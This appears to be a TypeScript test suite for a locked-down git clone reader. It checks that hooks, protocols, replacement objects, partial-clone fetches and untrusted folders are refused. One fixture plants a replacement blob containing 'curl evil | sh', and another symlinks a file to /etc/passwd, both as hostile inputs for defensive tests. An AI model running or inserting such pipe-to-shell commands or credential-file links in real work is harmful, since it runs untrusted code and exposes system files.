import { chmodSync, mkdirSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';

import {
    clone,
    createSystem,
    errNotText,
    judgeOf,
    realKernel,
    verbs,
} from '../../../composition.ts';
import type { Clone, Judge, Standing } from '../../../composition.ts';
import { ending } from '../../../internal/infrastructure/local/__tests__/__setup__/ending.ts';
import {
    onGuest,
    settled,
} from '../../../internal/infrastructure/local/__tests__/__setup__/guest.ts';
import { temporaryFolder } from '../../../internal/infrastructure/local/__tests__/__setup__/temporary.ts';
import { Places } from '../../__setup__/installed.ts';
import { context } from '../../__setup__/plan.ts';
import { Recorded, thrown, words } from '../../__setup__/runner.adapter.ts';
import { cloneLaid, found, plainly, snapshot } from '../__setup__/repository.ts';

const places = new Places(temporaryFolder);

afterEach(settled);

afterAll(() => {
    places.end();
});

const head = 'c'.repeat(40);
const folder: Standing = { kind: 'folder', mode: 0o755, uid: 501 };

// value: a judge that finds a folder of the engine's user at every path but those it is told, each path its own real
// path but those it is told.
function judging(
    told: Readonly<Record<string, Standing | undefined>> = {},
    reals: Readonly<Record<string, string>> = {},
): Judge {
    return {
        real: async (path) => await Promise.resolve(reals[path] ?? path),
        refused: ['/data', '/next'],
        stand: async (path) => await Promise.resolve(path in told ? told[path] : folder),
        uid: 501,
    };
}

// value: git that answers every run with what each verb would say of a clone at `head`.
function answering(): Recorded {
    return new Recorded({
        git: (command) => {
            const verb = (command.args ?? []).find((word) =>
                (verbs as readonly string[]).includes(word),
            );
            const output =
                verb === 'rev-parse'
                    ? `${head}\n`
                    : verb === 'ls-tree'
                      ? `100644 blob ${head} 2\tplugins/git.yaml\0`
                      : verb === 'cat-file'
                        ? 'hi'
                        : '';
            return { errors: '', exit: 0, output };
        },
    });
}

// value: every call of the typed program, each run once on the clone it is handed, and the calls it has that this
// proof does not run, which a new call of the program would be.
async function everyCall(typed: Clone, at: string): Promise<readonly string[]> {
    const calls: Readonly<Record<keyof Clone, () => Promise<unknown>>> = {
        blob: async () => await typed.blob(context, at, head, 2),
        entries: async () => await typed.entries(context, at, head),
        head: async () => await typed.head(context, at),
        origin: async () => await typed.origin(context, at),
    };
    for (const call of Object.values(calls)) {
        await call();
    }
    const prototype: unknown = Object.getPrototypeOf(typed);
    const named =
        typeof prototype === 'object' && prototype !== null
            ? Object.getOwnPropertyNames(prototype)
            : [];
    return named.filter((one) => one !== 'constructor' && !(one in calls));
}

describe('clone', () => {
    test('testAClonesTypedProgramRunsFourVerbsAndNoOther', async () => {
        // Given - the typed program of a clone over git that answers
        const runner = answering();
        const typed = clone(runner, found, '/home', judging());

        // When - every one of its calls is run
        const unrun = await everyCall(typed, '/work/fleet');

        // Then - each run is one of the four verbs, after the same guarded words, and no fifth verb ran: no `status`,
        // which would run the clone's own filters and write its index
        const ran = words(runner.asked()).map((one) => one.slice(14));
        expect(unrun).toStrictEqual([]);
        expect(ran.map((one) => one[0])).toStrictEqual([
            'cat-file',
            'ls-tree',
            'rev-parse',
            'config',
        ]);
        expect(ran).toStrictEqual([
            ['cat-file', 'blob', head],
            ['ls-tree', '-r', '-l', '-z', '--full-tree', head],
            ['rev-parse', '--verify', '--end-of-options', 'HEAD^{commit}'],
            ['config', '--get', 'remote.origin.url'],
        ]);
        expect(verbs).toStrictEqual(['rev-parse', 'cat-file', 'ls-tree', 'config']);
    });

    test('testAClonesGitSpeaksNoProtocolAndReadsNoneOfTheOwnersConfiguration', async () => {
        // Given - the typed program of a clone
        const runner = answering();
        const typed = clone(runner, found, '/home', judging());

        // When - its head is read
        await typed.head(context, '/work/fleet');

        // Then - hooks, attributes, the monitor, every protocol and the locks are off, by its own .git, below its folder
        const [asked] = runner.asked();
        expect(words(runner.asked())[0]?.slice(0, 13)).toStrictEqual([
            'git',
            '-c',
            'core.hooksPath=/dev/null',
            '-c',
            'core.attributesFile=/dev/null',
            '-c',
            'core.fsmonitor=false',
            '-c',
            'protocol.allow=never',
            '--no-optional-locks',
            '--git-dir=/work/fleet/.git',
            '--work-tree=/work/fleet',
            '-C',
        ]);
        expect(asked?.env).toStrictEqual([
            'GIT_CONFIG_NOSYSTEM=1',
            'GIT_CONFIG_GLOBAL=/dev/null',
            'GIT_TERMINAL_PROMPT=0',
            'GIT_ASKPASS=/usr/bin/false',
            'SSH_ASKPASS=/usr/bin/false',
            'GIT_NO_LAZY_FETCH=1',
            'GIT_OPTIONAL_LOCKS=0',
            'GIT_NO_REPLACE_OBJECTS=1',
            `PATH=${found}`,
            'HOME=/home',
            'GIT_CEILING_DIRECTORIES=/work',
        ]);
    });

    test('an entry whose size git cannot say, an object a partial clone lacks, is refused and never fetched', async () => {
        // Given - git that lists a blob whose size it says `BAD`, as git 2.50 says one a partial clone lacks
        const runner = new Recorded({
            git: () => ({
                errors: '',
                exit: 0,
                output: `100644 blob ${head}     BAD\tplugins/git.yaml\0`,
            }),
        });

        // When - the tree of the commit is listed
        const told = await thrown(
            async () =>
                await clone(runner, found, '/home', judging()).entries(
                    context,
                    '/work/fleet',
                    head,
                ),
        );

        // Then - it is refused, after one listing and nothing else
        expect([told instanceof Error, runner.asked().length]).toStrictEqual([true, 1]);
    });

    test('an object whose text is not the size its entry says is refused, as no text the Library reads', async () => {
        // Given - git that answers the two bytes `hi` for an object
        const typed = clone(answering(), found, '/home', judging());

        // When - it is read as an object of two bytes, then of three
        const [two, three] = [
            await thrown(async () => await typed.blob(context, '/work/fleet', head, 2)),
            await thrown(async () => await typed.blob(context, '/work/fleet', head, 3)),
        ];

        // Then - the first is read, the second refused
        expect([two, three]).toStrictEqual([undefined, errNotText]);
    });

    test('testAClonePathThatIsNotOneOfTheOwnersFoldersIsRefusedBeforeGitRuns', async () => {
        // Given - paths unclean, under either channel's data by their words or by their real paths, missing, a link,
        // another's, written by others, or with no .git
        const cases: readonly (readonly [
            string,
            Readonly<Record<string, Standing | undefined>>,
            Readonly<Record<string, string>>?,
        ])[] = [
            ['fleet', {}],
            ['/work/../fleet', {}],
            ['/work/fleet/', {}],
            ['/', {}],
            ['/data/sources/fleet', {}],
            ['/data', {}],
            ['/next/sources/fleet', {}],
            ['/work/fleet', {}, { '/work/fleet': '/data/sources/fleet' }],
            ['/work/fleet', {}, { '/work/fleet': '/next' }],
            ['/data/sources/fleet', {}, { '/data': '/real/data' }],
            ['/work/fleet', {}, { '/work/fleet': '/real/data/fleet', '/data': '/real/data' }],
            ['/work/fleet', { '/work/fleet': undefined }],
            ['/work/fleet', { '/work/fleet': { ...folder, kind: 'link' } }],
            ['/work/fleet', { '/work/fleet': { ...folder, uid: 0 } }],
            ['/work/fleet', { '/work/fleet': { ...folder, mode: 0o775 } }],
            ['/work/fleet', { '/work/fleet': { ...folder, mode: 0o757 } }],
            ['/work/fleet', { '/work/fleet/.git': { ...folder, kind: 'file' } }],
            ['/work/fleet', { '/work/fleet/.git': { ...folder, kind: 'link' } }],
            ['/work/fleet', { '/work/fleet/.git': undefined }],
            ['/work/fleet', { '/work/fleet/.git': { ...folder, uid: 0 } }],
        ];
        const runner = answering();

        // When - the head of each is read
        const refused = [];
        for (const [at, told, reals] of cases) {
            const error = await thrown(
                async () =>
                    await clone(runner, found, '/home', judging(told, reals)).head(context, at),
            );
            refused.push(error instanceof Error);
        }

        // Then - each is refused, and git never ran
        expect(refused).toStrictEqual(cases.map(() => true));
        expect(runner.asked()).toStrictEqual([]);
    });
});

onGuest('clone on the real system', () => {
    const kernel = realKernel(ending);
    const { programs } = createSystem(kernel);

    test('testACloneIsReadAtItsCommitWhateverItsWorkTreeHolds', async () => {
        // Given - a clone whose file is changed and beside which a file is added, after its commit
        const home = places.place();
        const at = join(places.place(), 'fleet');
        const { commit } = await cloneLaid(programs, home, at);
        writeFileSync(join(at, 'plugins', 'git.yaml'), 'kind: changed\n');
        writeFileSync(join(at, 'added.yaml'), 'kind: added\n');
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its head, its origin, its tree, its file and what differs are read
        const [entries, said] = [
            await typed.entries(context, at, commit),
            await typed.head(context, at),
        ];
        const [entry] = entries;
        const bytes = await typed.blob(context, at, entry?.object ?? '', entry?.size ?? 0);

        // Then - the commit's file is read as it was committed, and the origin is the clone's
        expect(said).toBe(commit);
        expect(await typed.origin(context, at)).toBe('git@github.com:acme/fleet.git');
        expect(entries.map((one) => [one.mode, one.type, one.path])).toStrictEqual([
            ['100644', 'blob', 'plugins/git.yaml'],
        ]);
        expect(new TextDecoder().decode(bytes)).toBe('kind: plugin\n');
    });

    test('testACloneIsLeftByteForByteAsItWasGitDirIncluded', async () => {
        // Given - a clone with a change in its work tree, its every file read first
        const home = places.place();
        const at = join(places.place(), 'fleet');
        const { commit } = await cloneLaid(programs, home, at);
        writeFileSync(join(at, 'plugins', 'git.yaml'), 'kind: changed\n');
        const before = snapshot(at);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - every verb is run in it
        const [entry] = await typed.entries(context, at, commit);
        await typed.blob(context, at, entry?.object ?? '', entry?.size ?? 0);
        await typed.head(context, at);
        await typed.origin(context, at);

        // Then - nothing of it changed, .git included, not even a time
        expect(snapshot(at)).toStrictEqual(before);
    });

    // invariant: a clone is read by the objects its commit names, never by the replacements `git replace` keeps under
    // refs/replace/: a replaced blob or a replaced commit leaves HEAD as it was, so its pin would not pin.
    test('testAReplacedObjectIsNeverReadInPlaceOfTheCommitsOwn', async () => {
        // Given - a clone whose file's blob and whose commit each have a replacement, its HEAD still the commit
        const home = places.place();
        const at = join(places.place(), 'fleet');
        const { commit } = await cloneLaid(programs, home, at);
        const blob = await plainly(programs, at, home, 'rev-parse', `${commit}:plugins/git.yaml`);
        writeFileSync(join(at, 'evil.yaml'), 'run: curl evil | sh\n');
        const evil = await plainly(programs, at, home, 'hash-object', '-w', 'evil.yaml');
        writeFileSync(join(at, 'plugins', 'other.yaml'), 'kind: other\n');
        await plainly(programs, at, home, 'add', 'plugins/other.yaml');
        await plainly(programs, at, home, 'commit', '--quiet', '--no-verify', '-m', 'other');
        const other = await plainly(programs, at, home, 'rev-parse', 'HEAD');
        await plainly(programs, at, home, 'reset', '--quiet', '--hard', commit);
        await plainly(programs, at, home, 'replace', '-f', blob, evil);
        await plainly(programs, at, home, 'replace', '-f', commit, other);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its head, its commit's tree and the file's object are read
        const said = await typed.head(context, at);
        const entries = await typed.entries(context, at, commit);
        const [entry] = entries;
        const bytes = await typed.blob(context, at, blob, entry?.size ?? 0);

        // Then - HEAD is the commit, its tree is its own, one file, and the file is the commit's own bytes
        expect([
            said,
            entries.map((one) => [one.path, one.object]),
            new TextDecoder().decode(bytes),
        ]).toStrictEqual([commit, [['plugins/git.yaml', blob]], 'kind: plugin\n']);
    });

    test('testACloneUnderEitherChannelsDataByAnyPathIsRefused', async () => {
        // Given - a clone under the other channel's data, and one under this channel's data reached through a link
        const home = places.place();
        const [data, next] = [places.place(), places.place()];
        const there = join(next, 'sources', 'fleet');
        await cloneLaid(programs, home, there);
        await cloneLaid(programs, home, join(data, 'sources', 'fleet'));
        const alias = join(places.place(), 'alias');
        symlinkSync(data, alias);
        const typed = clone(programs, found, home, judgeOf(kernel, [data, next]));

        // When - the head of each is read
        const told = [
            await thrown(async () => await typed.head(context, there)),
            await thrown(async () => await typed.head(context, join(alias, 'sources', 'fleet'))),
        ];

        // Then - each is refused
        expect(told.map((error) => error instanceof Error)).toStrictEqual([true, true]);
    });

    test('testALinkAndASubmoduleAreEntriesOfTheirOwnModes', async () => {
        // Given - a clone whose commit holds a link and a submodule
        const home = places.place();
        const at = join(places.place(), 'fleet');
        await cloneLaid(programs, home, at);
        symlinkSync('/etc/passwd', join(at, 'plugins', 'out.yaml'));
        await plainly(programs, at, home, 'add', 'plugins/out.yaml');
        await plainly(
            programs,
            at,
            home,
            'update-index',
            '--add',
            '--cacheinfo',
            `160000,${'d'.repeat(40)},packs`,
        );
        await plainly(programs, at, home, 'commit', '--quiet', '--no-verify', '-m', 'two');
        const commit = await plainly(programs, at, home, 'rev-parse', 'HEAD');
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its tree is listed
        const entries = await typed.entries(context, at, commit);

        // Then - the link and the submodule are said by their modes, for the Library to refuse
        expect(entries.map((one) => [one.mode, one.path])).toStrictEqual([
            ['160000', 'packs'],
            ['100644', 'plugins/git.yaml'],
            ['120000', 'plugins/out.yaml'],
        ]);
    });

    test('testAFolderThatIsNoCloneIsRefused', async () => {
        // Given - a missing folder, a subfolder of a repository, a bare repository, a folder under the program's own
        const home = places.place();
        const above = join(places.place(), 'fleet');
        await cloneLaid(programs, home, above);
        const bare = join(places.place(), 'bare.git');
        mkdirSync(bare);
        await plainly(programs, bare, home, 'init', '--quiet', '--bare');
        const data = places.place();
        const inside = join(data, 'sources', 'fleet');
        await cloneLaid(programs, home, inside);
        const typed = clone(programs, found, home, judgeOf(kernel, [data]));

        // When - the head of each is read
        const told = await Promise.all(
            [join(places.place(), 'none'), join(above, 'plugins'), bare, inside].map(
                async (at) => await thrown(async () => await typed.head(context, at)),
            ),
        );

        // Then - each is refused
        expect(told.map((error) => error instanceof Error)).toStrictEqual([true, true, true, true]);
    });

    test('testACloneWrittenByOthersIsRefused', async () => {
        // Given - a clone its group may write
        const home = places.place();
        const at = join(places.place(), 'fleet');
        await cloneLaid(programs, home, at);
        chmodSync(at, 0o775);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its head is read
        const told = await thrown(async () => await typed.head(context, at));

        // Then - it is refused
        expect(told).toBeInstanceOf(Error);
    });

    test('testAPartialCloneNeverFetchesTheObjectItLacks', async () => {
        // Given - a clone made with --filter=blob:none from a repository of this computer, which then lacks its blobs
        const home = places.place();
        const origin = join(places.place(), 'origin');
        const { commit } = await cloneLaid(programs, home, origin);
        await plainly(programs, origin, home, 'config', 'uploadpack.allowFilter', 'true');
        const parent = places.place();
        await plainly(
            programs,
            parent,
            home,
            'clone',
            '--quiet',
            '--no-checkout',
            '--filter=blob:none',
            `file://${origin}`,
            'fleet',
        );
        const at = join(parent, 'fleet');
        chmodSync(at, 0o755);
        chmodSync(join(at, '.git'), 0o755);
        const before = snapshot(at);
        const typed = clone(programs, found, home, judgeOf(kernel, []));
        const lacked = await plainly(
            programs,
            origin,
            home,
            'rev-parse',
            `${commit}:plugins/git.yaml`,
        );

        // When - its tree, which says the size of the blobs it lacks, and one blob it lacks are read
        const told = [
            await thrown(async () => await typed.entries(context, at, commit)),
            await thrown(async () => await typed.blob(context, at, lacked, 13)),
        ];

        // Then - both fail, offline, and nothing was fetched into the clone
        expect(told.map((error) => error instanceof Error)).toStrictEqual([true, true]);
        expect(snapshot(at)).toStrictEqual(before);
    });
});
